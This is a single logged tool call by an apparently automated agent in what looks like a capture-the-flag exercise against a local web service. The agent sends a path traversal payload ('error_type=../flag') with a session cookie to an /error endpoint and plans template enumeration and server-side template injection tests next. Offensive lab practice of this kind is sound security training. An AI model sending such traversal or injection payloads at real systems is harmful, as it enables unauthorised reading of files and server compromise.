# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若400则尝试其他static子目录路径或枚举已知模板文件","directly_call_identifier":"error_include_static_traversal_flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","keyword":"flag","method":"GET","query-params":"error_type=../flag\u0026error_message=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/error"},"next_movements":[{"id":"enumerate_static_templates","op":"doing"},{"id":"ssti_dynamic_include_test","op":"doing"}]}
```

